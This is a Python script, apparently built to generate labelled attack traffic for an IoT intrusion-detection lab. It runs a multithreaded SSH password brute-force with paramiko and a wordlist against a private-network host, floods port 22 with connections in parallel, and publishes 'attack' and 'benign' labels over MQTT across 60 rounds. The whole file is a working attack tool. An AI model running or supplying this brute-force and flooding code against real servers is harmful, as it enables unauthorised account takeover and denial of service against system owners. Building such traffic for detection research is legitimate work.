#!/usr/bin/env python3
# bf.py

import socket
import threading
import paramiko
import time
import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from paho.mqtt import client as mqtt_client

BROKER = "192.168.100.128"
TOPIC = "control/poweliteA/label"
TARGET = "192.168.100.44"
PORT = 22
USER = "testuser"
WORDLIST = r"C:\iot-power\sim\pass.txt"
THREADS = 12          # más threads
DELAY_PER_TRY = 0.1
TIMEOUT = 10

def mqtt_publish(label):
    client = mqtt_client.Client(client_id="ssh_brute", protocol=mqtt_client.MQTTv311)
    client.connect(BROKER, 1883, 60)
    client.publish(TOPIC, label)
    client.disconnect()

def semi_open_flood(duration=30):
    stop_time = time.time() + duration
    while time.time() < stop_time:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            s.connect((TARGET, PORT))
            time.sleep(0.05)
        except Exception:
            pass
        finally:
            try:
                s.close()
            except:
                pass

# --- fuerza bruta real con paramiko ---
def try_password(password):
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        ssh.connect(
            TARGET,
            username=USER,
            password=password,
            timeout=TIMEOUT,
            banner_timeout=TIMEOUT,
            auth_timeout=TIMEOUT
        )
        time.sleep(1.0)  # conexión exitosa (o auth OK), mantenla un rato
        ssh.close()
        time.sleep(DELAY_PER_TRY)
        return True, password

    except paramiko.AuthenticationException:
        # contraseña incorrecta pero handshake completo
        time.sleep(0.2)          # mantiene “peso” por intento fallido
        time.sleep(DELAY_PER_TRY)
        return False, password

    except (paramiko.SSHException, socket.error) as e:
        # errores tipo "Error reading SSH banner", resets, etc.
        time.sleep(0.2)          # NO disparar de nuevo inmediato
        time.sleep(DELAY_PER_TRY)
        return None, f"error: {e}"

def brute_force_round(passwords):
    with ThreadPoolExecutor(max_workers=THREADS) as ex:
        futures = {ex.submit(try_password, p): p for p in passwords}
        for fut in as_completed(futures):
            res, info = fut.result()
            if res:
                print(f"[✔] Contraseña encontrada: {info}")
                break

def main():
    mqtt_publish("attack")
    time.sleep(1.0)

    with open(WORDLIST, "r", encoding="utf-8", errors="ignore") as f:
        passwords = [ln.strip() for ln in f if ln.strip()]

    # lanzar flood semi-abierto en paralelo
    flood_thread = threading.Thread(target=semi_open_flood, args=(120,), daemon=True)
    flood_thread.start()

    print(f"Iniciando fuerza bruta combinada ({THREADS} threads) contra {TARGET}")
    brute_force_round(passwords)

    print("Publicando etiqueta benign...")
    mqtt_publish("benign")

if __name__ == "__main__":
    for i in range(60):
        print(f"\n===== RONDA {i+1} =====")
        main()
        time.sleep(5)
    print(datetime.datetime.now())
